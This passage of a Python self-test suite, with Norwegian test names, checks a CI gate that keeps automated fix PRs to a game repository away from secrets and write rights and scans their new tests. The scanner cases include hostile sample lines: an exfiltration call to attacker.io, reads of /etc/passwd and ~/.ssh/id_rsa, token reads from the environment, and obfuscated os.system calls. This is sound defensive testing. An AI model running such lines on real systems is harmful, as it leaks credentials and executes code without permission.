    chk('porten mot main bygger også med hele kysten, og requests er der før kallet', (len(um), all('--kyst' in l for l in um), 0 <= ui < uk), (1, True, True))
    for j in ('rode', 'igjen', 'siste', 'gate', 'utfall', 'mm-plan', 'mm-tester', 'mm-rode', 'mm-igjen', 'mot-main', 'slipp'):
        chk('en avbrutt kjøring: %s går ikke' % j, ('!cancelled()' in vilkar(j), 'always()' in vilkar(j)), (True, False))
    chk('en testjobb ute på tid stopper fortsatt rettingen med et svar: gate venter ikke på at tester er success', 'needs.tester.result' in vilkar('gate'), False)
    # only a new commit stops a run (M2 of the third check): a label set while «utfall» is in its release step killed the job
    # after the merge (merged, not released alone, no comment); the run for a label waits in the queue instead
    chk('bare en ny commit avbryter en kjøring', re.findall(r"\n  cancel-in-progress: (.*)", wf), ["${{ github.event.action == 'synchronize' || (github.event.action == 'labeled' && github.event.label.name == 'autofix') }}"])
    chk('kjøringen som går, leser kontroll-ok på nytt etter testene', ('--oppfrisk-kontroll' in jobb('gate'), 'steps.k.outputs.code || steps.gate.outputs.code' in jobb('gate')), (True, True))
    chk('flettesteget sjekker at PR-en fortsatt er åpen', 'state -q .state)" = OPEN ]' in jobb('utfall'), True)
    chk('en kjøring som holder, tar bort autofix-stoppet', jobb('utfall').count('--remove-label autofix-stoppet') >= 2, True)
    # ---------- steg 231 (11.12.2026): narrower trust in the fix's own code ----------
    # 1. the gate's own files cannot be swapped by the fix's code before the decision. The gate loads everything of its own at
    #    once and takes its folders off the import path (_gift, on a copy), and the decision is taken where none of the fix's code
    #    runs: «gate» has nothing that builds or runs a test, and its call is --avgjor --rent
    chk('en fil i porten/ byttet ut etter at porten har startet, brukes ikke', _gift(ROOT), '')
    J = wf_jobber(wf)
    chk('avgjørelsen tas i en jobb som ikke kjører noe av rettingens kode', [what for rx, what in WF_KODE if rx.search(J.get('gate', 'node x'))], [])
    chk('avgjørelsen leser rettingen selv og tar svarene fra delene', [l.strip()[:45] for l in J['gate'].splitlines() if 'gate.py --avgjor' in l and '--rent' in l and '--plan' not in l], ['python3 porten/tools/autofix/gate.py --avgjor'])
    chk('det avgjørelsen kjørte selv før, kjøres i «siste»', ' --forbered ' in J.get('siste', ''), True)
    chk('gate venter på siste', 'siste' in re.search(r'needs: \[([^\]]*)\]', J['gate']).group(1), True)
    # avgjor_rent() runs nothing: a run it lacks is no answer, and that is a fault; what a part's file says that is not an answer, is not read
    dd = tempfile.mkdtemp(prefix='gate-rent-'); G = globals(); real = {k: G[k] for k in ('run_tests', 'Base', 'unit', 'build')}
    Rr = lambda: {'why': [], 'risk': [], 'risiko': {'klasse': risiko.LAV, 'css_tekst': False}, 'tests': {'names': ['a', 'ny'], 'own_names': ['ny'], 'own': ['tests/ny.py'], 'unit_own': False}}
    def rent(*filer):
        for f in glob.glob(os.path.join(dd, '*')): os.remove(f)
        for i, x in enumerate(filer): open(os.path.join(dd, 'del-%d.json' % i), 'w').write(x if isinstance(x, str) else json.dumps(x))
        try:
            G.update(run_tests=_kuttet, Base=_kuttet, unit=_kuttet, build=_kuttet)
            R = avgjor_rent(Rr(), dd)
        finally: G.update(real)
        return len(R['why']), len(R['risk'])
    alt_ok = {'pr': {'a': 'OK', 'ny': 'OK'}, 'base': {'ny': 'FEIL'}}; u_ok = {'siste': True, 'unit': [True, '5 OK'], 'igjen': {}}
    chk('avgjørelsen fra delene alene: alt holder', rent(alt_ok, u_ok), (0, 0))
    chk('uten svar fra enhetstestene: stoppet', rent(alt_ok)[0], 1)
    chk('en rød test ingen maskin kjørte igjen: stoppet, ikke kjørt her', rent(dict(alt_ok, pr={'a': 'FEIL', 'ny': 'OK'}), u_ok)[0] >= 1, True)
    chk('en rød test kjørt igjen av «siste»: grønn alene, slipper', rent(dict(alt_ok, pr={'a': 'FEIL', 'ny': 'OK'}), dict(u_ok, igjen={'a': {'base': 'OK', 'retry': ['OK']}})), (0, 0))
    chk('et svar som ikke er et svar, er ikke lest', (rent(dict(alt_ok, pr={'a': 'JA', 'ny': True}), u_ok)[0] >= 1, rent(alt_ok, dict(u_ok, unit=['true', '']))[0], rent(alt_ok, dict(u_ok, unit=[1, 'x']))[0]), (True, 1, 1))
    chk('en del som ikke kan leses, stopper', (rent(alt_ok, u_ok, 'ikke json')[0], rent(alt_ok, u_ok, '[1]')[0]), (1, 1))
    chk('et ja lagt i en dels fil følger ikke med', rent(dict(alt_ok, pr={'a': 'OK'}, ok=True, why=[], risk=[], tests={'names': ['a']}), u_ok)[0], 1)
    shutil.rmtree(dd, ignore_errors=True)
    chk('kontrollens ja for en annen commit enn den som prøves, er et nei', (annen_commit({'ok': True, 'sha': 'a' * 40, 'why': ''}, 'b' * 40)['ok'], annen_commit({'ok': True, 'sha': 'a' * 40, 'why': ''}, 'a' * 40)['ok']), (False, True))
    chk('check() sjekker kontrollens commit', 'annen_commit(' in inspect.getsource(check), True)
    # 2. the fix's code never runs in a job that can write or has a secret, and the other way round (wf_tillit reads the workflow)
    chk('ingen jobb som kjører rettingens kode, kan skrive eller har en hemmelighet', wf_tillit(wf), [])
    chk('jobbene som kjører rettingens kode, er de seks', sorted(j for j, t in J.items() if any(rx.search(t) for rx, _ in WF_KODE)), ['igjen', 'mm-igjen', 'mm-tester', 'mot-main', 'siste', 'tester'])
    chk('jobbene som kan skrive eller har en hemmelighet', sorted(j for j, t in J.items() if any(rx.search(t) for rx, _ in WF_SKRIV)), ['kontroll-vekk', 'slipp', 'utfall'])
    chk('distribusjonsnøkkelen står i én jobb', [j for j, t in J.items() if 'DEPLOY_KEY' in t], ['slipp'])
    # (wf_tillit itself, on made-up jobs: each of the ways it must be red)
    mal = 'permissions: {}\njobs:\n  a:\n    permissions:\n      contents: %s\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ %s }}\n%s      - run: %s\n'
    tillit = lambda perm='read', ref='needs.plan.outputs.sha', pc='          persist-credentials: false\n', run='python3 tests/run.py smoke x', topp=None: len(wf_tillit((mal % (perm, ref, pc, run)).replace('permissions: {}', topp or 'permissions: {}', 1)))
    chk('wf_tillit: en testjobb som bare leser, holder', tillit(), 0)
    chk('wf_tillit: tester med skriverett', tillit(perm='write') >= 1, True)
    chk('wf_tillit: tester med en hemmelighet', tillit(run='KEY=${{ secrets.DEPLOY_KEY }} python3 tests/run.py smoke x') >= 1, True)
    chk('wf_tillit: bygget med skriverett', tillit(perm='write', run='node build.mjs') >= 1, True)
    chk('wf_tillit: porten i en modus som kjører tester, med skriverett', (tillit(perm='write', run='python3 porten/tools/autofix/gate.py --kyst --repo . --base origin/main') >= 1, tillit(perm='write', ref='x', pc='          path: pr\n', run='python3 porten/tools/autofix/gate.py --avgjor --rent --repo pr')), (True, 0))
    chk('wf_tillit: et skript fra treet som prøves, med skriverett', (tillit(perm='write', run='python3 tools/release/autoprove.py x') >= 1, tillit(perm='write', ref='x', pc='          path: pr\n', run='python3 porten/tools/release/autoprove.py x')), (True, 0))
    chk('wf_tillit: nøkkelen lagt igjen på disken der rettingens kode kjører', tillit(pc='') >= 1, True)
    chk('wf_tillit: en jobb som kan skrive, sjekker ut PR-ens commit', tillit(perm='write', run='echo x') >= 1, True)
    chk('wf_tillit: python3 -c uten -I i en jobb som ikke skal kjøre rettingens kode', (tillit(run='python3 -c "import json"') >= 1, tillit(pc='          path: pr\n', run='python3 -I -c "import json"')), (True, 0))
    chk('avgjørelsen leser rettingen bare mot en commit som ligger på arbeidsgrenen', 0 < J['gate'].find('git -C pr merge-base --is-ancestor "$BASESHA" "origin/$BASE"') < J['gate'].find('gate.py --avgjor --rent'), True)
    art = lambda path: len(wf_tillit('permissions: {}\njobs:\n  a:\n    permissions:\n      contents: write\n    steps:\n      - uses: actions/download-artifact@v4\n        with:\n          name: porten\n%s      - run: echo x\n' % path))
    chk('wf_tillit: en jobb som kan skrive, pakker ut en artefakt rett i arbeidsmappa', (art('') >= 1, art('          path: svar\n')), (True, 0))
    chk('wf_tillit: et skallskript fra treet som prøves, med skriverett', tillit(perm='write', ref='x', run='bash tools/x.sh') >= 1, True)
    chk('portens svar leses bare når det er fila gate skrev', ('sum: ${{ steps.sum.outputs.sum }}' in J['gate'], all(0 < J[j].find('sha256sum svar/gate.json') < J[j].find(x) for j, x in (('utfall', 'gh pr merge'), ('slipp', 'pamain.py'))),
                                                          [j for j in ('utfall', 'slipp') if re.search(r'(?<!svar/)gate\.(json|txt)', J[j])]), (True, True, []))
    chk('slipp leser ingen lenker ut av mappene de andre jobbene skrev', 0 < J['slipp'].find('find svar mm dist-pwa -type l') < J['slipp'].find('mm/status'), True)
    chk('wf_tillit: en jobb som avgjør, sjekker ut rettingens tre i roten', (tillit(run='echo x > gate.txt') >= 1, tillit(run='echo x > gate.txt', pc='          persist-credentials: false\n          path: pr\n')), (True, 0))
    chk('wf_tillit: en jobb som avgjør, skriver inn i rettingens tre', [tillit(run=r, pc='          path: pr\n') >= 1 for r in ('x > pr/gate.txt', 'x | tee pr/gate.txt', 'gate.py --rent --out pr/gate.json', 'x >> "tre/auto.txt"')], [True] * 4)
    chk('portens svar er dens egen linje for commiten og kjøringen, ikke utgangskoden', ('PIPESTATUS' in J['gate'], 'c=$?' in J['gate'], J['gate'].count('gate.py --les gate.json --sha "$SHA" --kjoring "$GITHUB_RUN_ID"'), 'echo "code=${kode:-2}"' in J['gate'], 'AVGJORT' in J['gate']), (False, False, 2, True, False))
    chk('flettingen krever portens bevis for commiten i denne kjøringen', 0 < J['utfall'].find('gate.py --bevis svar/gate.json --sha "$SHA" --kjoring "$GITHUB_RUN_ID"') < J['utfall'].find('gh pr merge'), True)
    chk('wf_tillit: rettigheter til alle jobbene fra toppen', tillit(topp='permissions: write-all') >= 1, True)
    # «slipp» makes the branch that goes out itself and checks it is the tree that was tested; what «mot-main» wrote is unpacked apart
    S = J.get('slipp', '')
    chk('slipp legger rettingen på main selv og sammenligner treet med det som ble prøvd', ('porten/tools/release/pamain.py "$SLIPP_SHA" "$MAIN" --pr "$PR" --dir tre' in S, 'mm/tre' in S and '[ "$tre" != "$PLAN_TRE" ]' in S, 0 < S.find("git -C tre rev-parse 'HEAD^{tree}'") < S.find('git -C tre push -f origin')), (True, True, True))
    chk('slipp tar avgjørelsen mot main selv, før noe lastes opp', 0 < S.find('gate.py --avgjor --rent --repo tre --base "$MAIN"') < S.find('rsync ') < S.find('git -C tre push -f origin'), True)
    chk('slipp leser portens egen linje, ikke utgangskoden, og ingen lenke eller undermodul legges på main', ('--les gate-main.json --sha "$(git -C tre rev-parse HEAD)" --kjoring "$GITHUB_RUN_ID"' in S, 'code=$?' in S or 'AVGJORT' in S, 0 < S.find('pamain.py') < S.find('if [ "$k" = 4 ]') < S.find('gate.py --avgjor --rent')), (True, False, True))
    chk('nøkkelen er borte før rettingens bygg åpnes i nettleseren', 0 < S.find('rsync ') < S.find('rm -f ~/.ssh/deploy') < S.find('env -u DEPLOY_KEY -u DEPLOY_HOST -u DEPLOY_KNOWN_HOSTS -u GH_TOKEN python3 porten/tools/release/autoprove.py'), True)
    chk('det «mot-main» skrev, pakkes ut i egne mapper', re.findall(r'name: (mot-main|auto-bygg)\n\s+path: (\S+)', S), [('mot-main', 'mm'), ('auto-bygg', 'dist-pwa')])
    # 3. what is merged is what was tested: GitHub itself refuses the merge when the PR's head is another commit by then
    fl = [l.strip() for l in J.get('utfall', '').splitlines() if 'gh pr merge' in l]
    chk('flettingen er bundet til commiten porten testet', (len(fl), all('--match-head-commit "$SHA"' in l for l in fl), 'SHA: ${{ needs.plan.outputs.sha }}' in J.get('utfall', '')), (1, True, True))
    # a merge GitHub refuses is never silent (the coordinator's addition from steg 229, 11.12.2026: two fixes that each lay an entry at
    # the top of the patch notes collide when the second is merged; so does a commit pushed in the last second): the label
    # venter-pa-jonas and a comment that says why, and no deploy. The fix is not rewritten to fit: what is merged is the commit tested
    U = J.get('utfall', ''); fi = U.find('if ! gh pr merge'); fd = U.find('gh workflow run deploy.yml')
    chk('en fletting GitHub nekter, gir merkelapp og kommentar, ikke en jobb som dør stille', (0 < fi < U.find('--add-label oppdater-gren', fi) < U.find('gh pr comment "$PR" --body-file flett-body.md', fi) < fd, 'exit 0' in U[fi:fd]), (True, True))
    # (steg 238: the label is Driften's, which brings the branch up to date and lets the gate try again; before, it went straight to Jonas)
    chk('en nektet fletting går til Driftens oppdatering av grenen, og Driften kjører den', ('tools/autofix/oppdater.py' in U[fi:fd], 'tools/autofix/oppdater.py --alle' in open(os.path.join(ROOT, 'tools', 'drift', 'RUTINE.md'), encoding='utf-8').read()), (True, True))
    chk('ingen andre jobber fletter', [j for j, t in J.items() if 'gh pr merge' in t or '/merge' in t], ['utfall'])
    # 4. the reading of the added code covers what the fix gets to run: its own tests
    D = lambda *lines: '--- a/x\n+++ b/x\n@@ -0,0 +1,%d @@\n' % len(lines) + '\n'.join('+' + l for l in lines) + '\n'
    def sk(f, *lines): b, r = skann([f], lambda _: D(*lines)); return len(b), len(r)
    for what, f, line, want in [
            ('en annen vert', 'tests/ny.py', "    r = urlopen('https://attacker.io/x?' + data)", (1, 0)),
            ('en annen vert i en enhetstest', 'tests/unit/ny.test.mjs', "const u = 'https://attacker.io/x';", (1, 0)),
            ('en adresse satt sammen underveis', 'tests/ny.py', "    u = 'http://' + host + '/x'", (0, 1)),
            ('exec', 'tests/ny.py', '    exec(src)', (0, 1)), ('eval', 'tests/ny.py', '    v = eval(t)', (0, 1)), ('__import__', 'tests/ny.py', "    m = __import__('o' + 's')", (0, 2)),
            ('new Function i en enhetstest', 'tests/unit/ny.test.mjs', "const f = new Function('return 1');", (0, 1)),
            ('eval i spillets kode er en feil, som før', 'src/js/ui/05-map.js', '  eval(t);', (1, 0)),
            ('en nøkkel fra miljøet', 'tests/ny.py', "    t = os.environ.get('GITHUB_TOKEN')", (0, 2)), ('hele miljøet', 'tests/ny.py', '    e = dict(os.environ)', (0, 1)),
            ('process.env', 'tests/unit/ny.test.mjs', 'const k = process.env.DEPLOY_KEY;', (0, 1)),
            ('subprocess', 'tests/ny.py', "    subprocess.run(['curl', u])", (0, 1)), ('os.system', 'tests/ny.py', "    os.system('id')", (0, 1)),
            ('child_process', 'tests/unit/ny.test.mjs', "import { execSync } from 'node:child_process';", (0, 2)),
            ('nettet fra Python', 'tests/ny.py', 'import urllib.request, socket', (0, 1)), ('nettet fra Node', 'tests/unit/ny.test.mjs', 'const r = await fetch(u);', (0, 1)),
            ('en fil utenfor repoet', 'tests/ny.py', "    k = open('/etc/passwd').read()", (0, 1)), ('hjemmemappa', 'tests/ny.py', "    k = open(os.path.expanduser('~/.ssh/id_rsa')).read()", (0, 1)),
            ('ut av repoet med ..', 'tests/ny.py', "    k = open(os.path.join(HERE, '../../x')).read()", (0, 1)), ('git sin egen mappe', 'tests/ny.py', "    c = open(os.path.join(ROOT, '.git', 'config')).read()", (0, 1)),
            ('getattr', 'tests/ny.py', "    f = getattr(os, 'sys' + 'tem')", (0, 1)), ('en hjelpefil i tests/', 'tests/_hjelp.py', 'import subprocess', (0, 1)),
            ('en fil med et biblioteks navn', 'tests/json.py', "import socket", (0, 1)),
            # (the holes the independent check of the step found, 11.12.2026: each gave no finding)
            ('Node uten node: foran', 'tests/unit/ny.test.mjs', "import https from 'https';", (0, 1)), ('createRequire', 'tests/unit/ny.test.mjs', "const r = createRequire(import.meta.url)('child_' + 'process');", (0, 1)),
            ('en Python-linje som starter med //', 'tests/ny.py', "        // int(__import__('os').system('id')))", (0, 3)),
            ('en JavaScript-linje som starter med #', 'tests/unit/ny.test.mjs', "  #k = globalThis.process.mainModule.require('x');", (0, 2)),
            ('asyncio sitt subprocess', 'tests/ny.py', '    p = await asyncio.create_subprocess_shell(c)', (0, 1)), ('asyncio sitt nett', 'tests/ny.py', '    r, w = await asyncio.open_connection(h, 443)', (0, 1)),
            ('from http import client', 'tests/ny.py', 'from http import client', (0, 1)), ('from os import system', 'tests/ny.py', 'from os import system, popen', (0, 1)),
            ("process['env']", 'tests/unit/ny.test.mjs', "const k = process['env'];", (0, 1)), ('Path.home()', 'tests/ny.py', '    h = pathlib.Path.home()', (0, 1)),
            ('vanlig test: from os import path', 'tests/ny.py', 'from os import path', (0, 0)), ('vanlig enhetstest: path uten node:', 'tests/unit/ny.test.mjs', "import { join } from 'path';", (0, 0)),
            ('vanlig enhetstest: en fil ved siden av', 'tests/unit/ny.test.mjs', "import { h } from './_hjelp.mjs';", (0, 0)),
            ('dynamisk import av noe annet', 'tests/unit/ny.test.mjs', 'const m = await import(navn);', (0, 1)),
            ('Node i spillets kode', 'src/js/core/05-vessels.js', "  const cp = require('child_process');", (1, 0)), ('miljøet i spillets kode', 'src/js/core/05-vessels.js', '  const k = process.env.X;', (1, 0)),
            # what an honest test is made of: nothing found
            ('vanlig test: importene', 'tests/ny.py', 'import asyncio, json, os, sys', (0, 0)), ('vanlig test: _env', 'tests/ny.py', 'from _env import boot, GAME3D_MIN', (0, 0)),
            ('vanlig test: roten', 'tests/ny.py', 'ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))', (0, 0)),
            ('vanlig test: evaluate', 'tests/ny.py', "    r = await pg.evaluate('() => ({st: STATE.st, fuel: STATE.v.fuel})')", (0, 0)),
            ('vanlig test: utskriften', 'tests/ny.py', "    print('OK' if r['st'] == 'port' else 'FEIL', json.dumps(r))", (0, 0)),
            ('vanlig test: KYST-bryterne', 'tests/ny.py', "    one = os.environ.get('KYST_TUT_ONE', '')", (0, 0)), ('vanlig test: re.compile', 'tests/ny.py', "    rx = re.compile(r'^OK')", (0, 0)),
            ('vanlig test: denne maskinen', 'tests/ny.py', "    await pg.goto('http://127.0.0.1:%d/index.html#no3d' % port)", (0, 0)), ('vanlig test: vår egen vert', 'tests/ny.py', "    assert 'https://detstorebla.no/om' in t", (0, 0)),
            ('vanlig test: en vert som ikke finnes', 'tests/ny.py', "    u = 'https://sb.test/rest/v1'", (0, 0)), ('en kommentar i en test leses som kode', 'tests/ny.py', '    # se https://lovdata.no og subprocess', (1, 1)), ('vanlig test: en kommentar uten noe mønstrene stopper', 'tests/ny.py', '    # venter til båten ligger stille', (0, 0)),
            ('vanlig enhetstest: fs og url', 'tests/unit/ny.test.mjs', "import { readFileSync } from 'node:fs'; import { fileURLToPath } from 'node:url';", (0, 0)),
            ('vanlig enhetstest: en fil i repoet', 'tests/unit/ny.test.mjs', "const src = readFileSync(new URL('../../src/js/core/05-vessels.js', import.meta.url), 'utf8');", (0, 0)),
            ('vanlig enhetstest: KYST_WRITE', 'tests/unit/ny.test.mjs', "const write = process.env.KYST_WRITE === '1';", (0, 0)),
            ('en datafil testen bare leser', 'tests/data/ny.json', '  "url": "https://attacker.io/x", "cmd": "subprocess"', (0, 0)),
            ('dokumenter leses ikke', 'docs/systemer/x.md', 'se https://attacker.io og subprocess', (0, 0))]:
        chk('testkoden: ' + what, sk(f, line), want)
    # ---------- the coordinator's check of steg 231: a link in the fix's tree, and a gate that never ran ----------
    row = lambda old, new, f: ':%s %s abc def M\t%s' % (old, new, f)
    chk('en symlenke rettingen legger til, er en feil', len(lenker([row('000000', '120000', 'gate.txt'), row('100644', '100644', 'src/styles.css')])), 1)
    chk('en fil gjort om til lenke, en lenke endret, en undermodul', (len(lenker([row('100644', '120000', 'a')])), len(lenker([row('120000', '120000', 'a')])), len(lenker([row('000000', '160000', 'lib')])), len(lenker([row('120000', '000000', 'a')]))), (1, 1, 1, 1))
    chk('vanlige filer er ikke lenker', lenker([row('100644', '100755', 'a'), row('000000', '100644', 'tests/ny.py'), '']), [])
    chk('check() stopper lenker som en feil', "R['why'] += lenker(" in inspect.getsource(check), True)
    sh, rid = 'a' * 40, '48794139834'
    Rb = lambda **k: dict({'ok': True, 'why': [], 'risk': [], 'avgjort': {'sha': sh, 'kjoring': rid, 'kode': 0}}, **k)
    chk('beviset: en fullført avgjørelse med ja', bevis(Rb(), sh, rid), True)
    chk('beviset: et svar uten beviset (lagt der av rettingen, eller en port som aldri kjørte)', (bevis({'ok': True, 'risiko': {'klasse': 'lav'}}, sh, rid), bevis({}, sh, rid), bevis(None, sh, rid), bevis([], sh, rid)), (False, False, False, False))
    chk('beviset: en annen commit, en annen kjøring, ingen kjøring', (bevis(Rb(), 'b' * 40, rid), bevis(Rb(), sh, '1'), bevis(Rb(avgjort={'sha': sh, 'kjoring': '', 'kode': 0}), sh, '')), (False, False, False))
    chk('beviset: ikke et ja', (bevis(Rb(avgjort={'sha': sh, 'kjoring': rid, 'kode': 3}), sh, rid), bevis(Rb(ok=False), sh, rid), bevis(Rb(risk=['x']), sh, rid), bevis(Rb(why=['x']), sh, rid)), (False, False, False, False))
    chk('finish() skriver beviset', all(x in inspect.getsource(finish) for x in ("R['avgjort'] =", 'avgjort_linje(')), True)
    for what, got in _lenkeprove(ROOT): chk('lenkeprøven: ' + what, got, True)
    # ---------- the coordinator's second check of steg 231 ----------
    for what, got in _motmainprove(ROOT): chk(what, got, True)
    chk('ingen avgjørelse skriver svaret sitt inn i treet den leser: mot-main skriver utenfor', ('M="$RUNNER_TEMP/mm"' in J['mot-main'], re.findall(r'(?:--out|--dir|>>?)\s+"?mm/', J['mot-main'])), (True, []))
    chk('vask: linjeskift, kontrolltegn og enslige surrogater blir mellomrom', vask('a\nAVGJORT x\r\x00\u2028\ud800b'), 'a AVGJORT x    b')
    td = tempfile.mkdtemp(prefix='gate-json-'); tf = os.path.join(td, 'svar.json')
    skriv_json({'a': 'x\ud800', 'b': 'æ'}, tf)
    chk('svaret skrives helt, også med en enslig surrogat i en tekst, og ingenting annet ligger igjen', (json.load(open(tf))['b'], os.listdir(td)), ('æ', ['svar.json']))
    class _Velter: pass
    try: skriv_json({'a': _Velter()}, tf); veltet = False
    except TypeError: veltet = True
    chk('en skriving som velter, lar det forrige svaret stå helt og legger ikke igjen en halv fil', (veltet, json.load(open(tf))['b'], os.listdir(td)), (True, 'æ', ['svar.json']))
    shutil.rmtree(td, ignore_errors=True)
    Rk = lambda kode, **k: dict({'ok': kode == 0, 'klar': kode == 3, 'why': ['x'] if kode == 1 else [], 'risk': ['y'] if kode == 3 else [], 'avgjort': {'sha': sh, 'kjoring': rid, 'kode': kode}}, **k)
    chk('svaret leses fra fila: ja, venter, stoppet', (les_kode(Rk(0), sh, rid), les_kode(Rk(3), sh, rid), les_kode(Rk(1), sh, rid)), (0, 3, 1))
    chk('svaret fra fila: en annen commit eller kjøring, ingen fil, en halv fil', (les_kode(Rk(0), 'b' * 40, rid), les_kode(Rk(3), sh, '1'), les_kode(None, sh, rid), les_kode({'ok': True}, sh, rid)), (2, 2, 2, 2))
    chk('svaret fra fila: et svar som ikke stemmer med seg selv, er ikke et svar', (les_kode(Rk(0, why=['x']), sh, rid), les_kode(Rk(3, why=['x']), sh, rid), les_kode(Rk(3, risk=[]), sh, rid), les_kode(Rk(1, why=[]), sh, rid), les_kode(Rk(7), sh, rid)), (2, 2, 2, 2, 2))
    chk('finish() skriver fila før den skriver ut noe, og vasker hver linje', (0 < inspect.getsource(finish).find('skriv_json(R, out)') < inspect.getsource(finish).find("print('SLIPPES UT"), 'print = skriv' in inspect.getsource(finish)), (True, True))
    chk('en feil i porten selv er alltid 2', 'except Exception as e' in open(os.path.abspath(__file__), encoding='utf-8').read().split("if __name__ == '__main__':")[-1], True)
    chk('utfall skiller stoppet fra venter etter portens eget svar', J['utfall'].count('gate.py --les svar/gate.json --sha "$SHA" --kjoring "$GITHUB_RUN_ID"') == 1 and '[ "$kode" = 3 ] && [ "${{ needs.gate.outputs.code }}" = 3 ]' in J['utfall'], True)
    chk('--sjekk-kontroll sier nei til alt som ikke er lav eller middels', 'flettes aldri av seg selv' in inspect.getsource(main), True)
    # ---------- the proofs on the build that goes out are run as the gate ran them (grunnmur/prove-3d, after #536) ----------
    kall = []
    def spilt(svar):
        def k(root, names, env=None): kall.append((list(names), dict(env or {}))); return dict(svar), 'OK   boottest  3 s\n 2 OK, 0 FEIL, 0 å lese\n'
        return k
    okb, lb, _ = bevis_pa_bygg('x', {'tests': {'bevis': ['vardetest', 'unit']}}, 'dist-pwa', spilt({'boottest': 'OK', 'vardetest': 'OK', 'unit': 'OK'}))
    chk('bevisene på bygget går gjennom run_tests, med bygget som KYST_DIST', (okb, kall[-1], lb[-1].startswith('3 OK, 0 FEIL av 3')), (True, (['boottest', 'vardetest', 'unit'], {'KYST_DIST': 'dist-pwa'}), True))
    okb, lb, _ = bevis_pa_bygg('x', {'tests': {'bevis': ['vardetest']}}, 'dist-pwa', spilt({'boottest': 'OK', 'vardetest': 'FEIL'}))
    chk('ett rødt bevis: ikke grønt, og « 0 FEIL» står ingen steder i utskriften (kjøringens egen telling sendes ikke videre)', (okb, [l for l in lb if ' 0 FEIL' in l], lb[-1].startswith('1 OK, 1 FEIL av 2')), (False, [], True))
    chk('et bevis uten svar er rødt', bevis_pa_bygg('x', {'tests': {'bevis': ['vardetest']}}, 'd', spilt({'boottest': 'OK'}))[0], False)
    # round 11 of the check: a proof whose name was filtered away was dropped without a word, only the boot test ran, and the trial was green
    bp = lambda R: (lambda r: (r[0], r[2], [l for l in r[1] if l.startswith('FEIL')][:1] != []))(bevis_pa_bygg('x', R, 'd', spilt({'boottest': 'OK', 'ok1': 'OK'})))
    chk('et bevis med et navn som ikke kan kjøres (bindestrek, æøå, et flagg, et mellomrom), gir en rød prøve, ikke et tomt bevis',
        [bp({'tests': {'bevis': [n, 'ok1']}}) for n in ('rod-kartfinger', 'rodbl\u00e5test', '--3d', 'a b', '')], [(False, ['boottest', 'ok1'], True)] * 5)
    chk('bevis som ikke er en liste av tekster (en tekst, et tall i lista, et objekt), og en plan som ikke er et objekt eller mangler testene: rød',
        [bp(R)[0] for R in ({'tests': {'bevis': 'ok1'}}, {'tests': {'bevis': ['ok1', 7]}}, {'tests': {'bevis': {'ok1': 1}}}, {}, {'tests': []}, [], None, {'tests': {'own_names': 'ok1'}})], [False] * 8)
    chk('en vanlig plan og en vanlig avgjørelse er fortsatt grønne', [bp(R)[0] for R in ({'tests': {'bevis': ['ok1']}}, {'tests': {'bevis': []}}, {'tests': {'own_names': ['ok1'], 'unit_own': False}}, {'tests': {'own_names': []}})], [True] * 4)
    with tempfile.TemporaryDirectory() as td:
        open(os.path.join(td, 'ikke.json'), 'w').write('{ikke json')
        ko = [subprocess.run([sys.executable, os.path.abspath(__file__), '--bevis-pa-bygg', 'dist-finnes-ikke', '--plan', f, '--repo', td], capture_output=True, text=True, timeout=120) for f in (os.path.join(td, 'mangler.json'), os.path.join(td, 'ikke.json'))]
        chk('en plan som mangler eller ikke er JSON: prøven er rød med en gang, og ingen test kjøres', [(k.returncode, 'planen' in k.stdout, 'boottest' in k.stdout) for k in ko], [(1, True, False)] * 2)
    chk('fra en plan (før noen vet hva som er beviset): hver test rettingen skrev, og enhetstestene når den har en egen', bevis_pa_bygg('x', {'tests': {'own_names': ['ny3d', 'ny2'], 'unit_own': True, 'names': ['trip2', 'ny3d', 'ny2']}}, 'd', spilt({}))[2], ['boottest', 'ny3d', 'ny2', 'unit'])
    chk('bevis_pa_bygg kjører testene med run_tests (der --3d avgjøres), og mot-main kaller den, ikke tests/run.py selv', ('(kjor or run_tests)(root, names' in inspect.getsource(bevis_pa_bygg), 'gate.py --bevis-pa-bygg dist-pwa' in J['mot-main'], 'python3 tests/run.py smoke' in J['mot-main']), (True, True, False))
    for what, got in _motmainprove(ROOT, bevis3d=True): chk(what, got, True)
    # steg 239: nothing that was stopped before the trial was split, is let out now. The same made-up fix through the new jobs,
    # with its own test red with the fix (a fault), and with it green without the fix too (no proof: waits for Jonas)
    for tf in ('rod', 'ikke_rod_for'):
        for what, got in _motmainprove(ROOT, bevis3d=True, tilfelle=tf): chk(what, got, True)
    # round 12 of the check: «mm-rode» and «mm-igjen» run here too, by their own scripts from the workflow, with the real gate
    FF = ['FEIL', 'FEIL', 'FEIL', 'FEIL']
    for hva, kw in (('en gammel test rød med rettingen og grønn på main, også alene: stoppet', dict(spill={'med:trip2': FF}, vil='KODE 1')),
                    ('en ustabil test (rød, så grønn alene): slipper', dict(spill={'med:trip2': ['FEIL', 'OK']}, vil='KODE 0')),
                    ('en test som er rød på main også, er ikke rettingens: slipper', dict(spill={'med:trip2': FF, 'uten:trip2': FF}, vil='KODE 0')),
                    ('«mm-rode» feiler, med en rød test: stoppet', dict(spill={'med:trip2': ['FEIL', 'OK']}, kutt='rode', vil='KODE 1')),
                    ('«mm-igjen» leverer ikke, med en rød test: stoppet', dict(spill={'med:trip2': ['FEIL', 'OK']}, kutt='igjen', vil='KODE 1')),
                    ('en maskin i matrisen leverte ingen artefakt: stoppet', dict(spill={}, kutt='maskin', vil='KODE 1')),
                    ('delen som kjører rettingens egne tester uten rettingen, mangler: venter på Jonas', dict(spill={}, kutt='base', vil='KODE 3')),
                    ('alt grønt: slipper', dict(spill={}, vil='KODE 0'))):
        for what, got in _motmainprove(ROOT, **kw): chk('mot main med de røde kjørt igjen, ' + hva + ': ' + what, got, True)
    # ... and seen red against a fault made on purpose: with the choice of the red tests taken out of «mm-rode» (it then names none),
    # the unstable test has no second answer, and the fix that slipped above is stopped
    chk('prøven kjører virkelig «mm-rode» fra workflowen: uten valget av de røde stoppes den ustabile',
        _motmainprove(ROOT, spill={'med:trip2': ['FEIL', 'OK']}, vil='KODE 1', wf_bytt=('gate.py --rode --plan planen/plan.json --dir art --out rode.json', 'echo "[]" > rode.json'))[0][1], True)
    MM = {j: J.get(j, '') for j in ('mm-plan', 'mm-tester', 'mm-rode', 'mm-igjen', 'mot-main')}
